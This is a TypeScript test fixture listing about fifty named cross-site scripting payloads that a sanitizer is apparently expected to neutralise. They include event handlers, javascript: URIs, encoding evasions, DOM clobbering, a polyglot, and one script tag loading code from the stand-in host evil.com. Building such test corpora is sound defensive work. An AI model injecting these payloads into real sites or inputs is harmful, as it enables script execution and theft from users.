// Source fixture for the Rust sanitizer test backend_owasp_corpus.
const OWASP_PAYLOADS: Array<{ name: string; payload: string }> = [
	// Basic script injection
	{
		name: "basic script tag",
		payload: '<script>alert(1)</script>',
	},
	{
		name: "script tag with src",
		payload: '<script src="http://evil.com/xss.js"></script>',
	},
	{
		name: "script tag uppercase",
		payload: '<SCRIPT>alert(1)</SCRIPT>',
	},
	{
		name: "script tag mixed case",
		payload: '<ScRiPt>alert(1)</ScRiPt>',
	},

	// Image-based event handlers
	{
		name: "img onerror",
		payload: '<img src=x onerror=alert(1)>',
	},
	{
		name: "img onerror double-quotes",
		payload: '<img src=x onerror="alert(1)">',
	},
	{
		name: "img onerror single-quotes",
		payload: "<img src=x onerror='alert(1)'>",
	},
	{
		name: "img src=javascript",
		payload: '<img src="javascript:alert(1)">',
	},
	{
		name: "img with tab in onerror",
		payload: '<img src=x\tonerror=alert(1)>',
	},
	{
		name: "img with newline in onerror",
		payload: '<img src=x\nonerror=alert(1)>',
	},

	// SVG-based payloads
	{
		name: "svg onload",
		payload: '<svg onload=alert(1)>',
	},
	{
		name: "svg/script combination",
		payload: '<svg><script>alert(1)</script></svg>',
	},
	{
		name: "svg animate",
		payload: '<svg><animate onbegin=alert(1)>',
	},

	// javascript: URI scheme
	{
		name: "href javascript:",
		payload: '<a href="javascript:alert(1)">click</a>',
	},
	{
		name: "href javascript: with spaces",
		payload: '<a href="  javascript:alert(1)">click</a>',
	},
	{
		name: "href javascript: uppercase",
		payload: '<a href="JAVASCRIPT:alert(1)">click</a>',
	},
	{
		name: "href javascript: encoded",
		payload: '<a href="java&#115;cript:alert(1)">click</a>',
	},
	{
		name: "href javascript: with tab",
		payload: "<a href=\"java\tscript:alert(1)\">click</a>",
	},
	{
		name: "href vbscript:",
		payload: '<a href="vbscript:alert(1)">click</a>',
	},

	// data: URI scheme
	{
		name: "href data:text/html",
		payload: '<a href="data:text/html,<script>alert(1)</script>">click</a>',
	},
	{
		name: "img src data:text/html",
		payload: '<img src="data:text/html,<script>alert(1)</script>">',
	},
	{
		name: "iframe src data:text/html",
		payload: '<iframe src="data:text/html,<script>alert(1)</script>">',
	},

	// Event handlers on various elements
	{
		name: "body onload",
		payload: '<body onload=alert(1)>',
	},
	{
		name: "input onfocus",
		payload: '<input onfocus=alert(1) autofocus>',
	},
	{
		name: "div onmouseover",
		payload: '<div onmouseover=alert(1)>hover</div>',
	},
	{
		name: "p onclick",
		payload: '<p onclick="alert(1)">text</p>',
	},
	{
		name: "select onchange",
		payload: '<select onchange=alert(1)>',
	},
	{
		name: "details ontoggle",
		payload: '<details ontoggle=alert(1) open>',
	},

	// Encoding evasions
	{
		name: "HTML entity encoded script",
		payload: '&lt;script&gt;alert(1)&lt;/script&gt;',
	},
	{
		name: "URL encoded script",
		payload: '%3Cscript%3Ealert(1)%3C/script%3E',
	},
	{
		name: "null byte in tag",
		payload: '<scr\x00ipt>alert(1)</scr\x00ipt>',
	},
	{
		name: "comment breaking",
		payload: '<!--<script>alert(1)//-->',
	},

	// Nested/broken tags
	{
		name: "nested script tags",
		payload: '<scr<script>ipt>alert(1)</scr</script>ipt>',
	},
	{
		name: "unclosed script",
		payload: '<script>alert(1)',
	},

	// CSS-based payloads — style attribute is stripped entirely (no ALLOWED_ATTR)
	// so CSS expression and url(javascript:) attacks are blocked at the attribute level.
	{
		name: "style expression (IE)",
		payload: '<div style="width:expression(alert(1))">text</div>',
	},
	{
		name: "style url javascript",
		// style attribute is forbidden — entire style= is stripped by DOMPurify.
		// The div element is kept but its style attribute is removed.
		payload: '<div style="background:url(javascript:alert(1))">safe text</div>',
	},
	{
		name: "link stylesheet javascript",
		payload: '<link rel="stylesheet" href="javascript:alert(1)">',
	},

	// Meta refresh
	{
		name: "meta http-equiv refresh",
		payload: '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
	},

	// Object/embed/applet
	{
		name: "object data javascript",
		payload: '<object data="javascript:alert(1)">',
	},
	{
		name: "embed src javascript",
		payload: '<embed src="javascript:alert(1)">',
	},

	// Plaintext attacks that look like HTML
	{
		name: "angle bracket injection",
		payload: '<<script>alert(1)<</script>>',
	},
	{
		name: "multiline payload",
		payload: '<img\nsrc=x\nonerror=alert(1)>',
	},

	// Mixed content
	{
		name: "legitimate text with payload",
		payload: 'Normal text <img src=x onerror=alert(1)> more text',
	},
	{
		name: "payload in heading",
		payload: '# Safe Heading\n\n<script>alert(1)</script>',
	},
	{
		name: "payload in code block",
		payload: '```\n<script>alert(1)</script>\n```',
	},

	// DOM clobbering
	{
		name: "dom clobbering id=location",
		payload: '<a id="location" href="javascript:alert(1)">x</a>',
	},
	{
		name: "dom clobbering form with name",
		payload: '<form id="x"><input name="action" value="javascript:alert(1)"></form>',
	},

	// Prototype pollution via HTML
	{
		name: "img with __proto__",
		payload: '<img __proto__="polluted">',
	},

	// XSS in data attributes (data-* attrs are NOT event handlers; tested to
	// ensure DOMPurify keeps data-* but drops real event handlers)
	{
		name: "inline event on span",
		payload: '<span onmouseover="alert(1)">hover</span>',
	},

	// Polyglot XSS
	{
		name: "polyglot payload",
		payload: 'javascript:/*--></title></style></textarea></script></xmp><svg/onload=\'+/"/+/onmouseover=1/+/[*/[]/+alert(1)//\'>',
	},

	// Scriptless XSS via CSS
	{
		name: "style tag with import",
		payload: '<style>@import "javascript:alert(1)";</style>',
	},
];
